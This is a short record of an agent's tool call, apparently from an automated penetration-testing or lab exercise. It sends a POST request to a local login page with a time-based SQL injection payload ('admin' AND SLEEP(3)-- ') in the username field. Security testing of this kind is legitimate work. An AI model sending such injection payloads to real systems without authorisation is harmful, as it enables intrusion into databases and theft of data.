# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_identifier":"sqli_sleep_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND SLEEP(3)-- \u0026password=anything","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/login.php"},"identifier":"sqli_sleep_test","next_movements":[]}
```

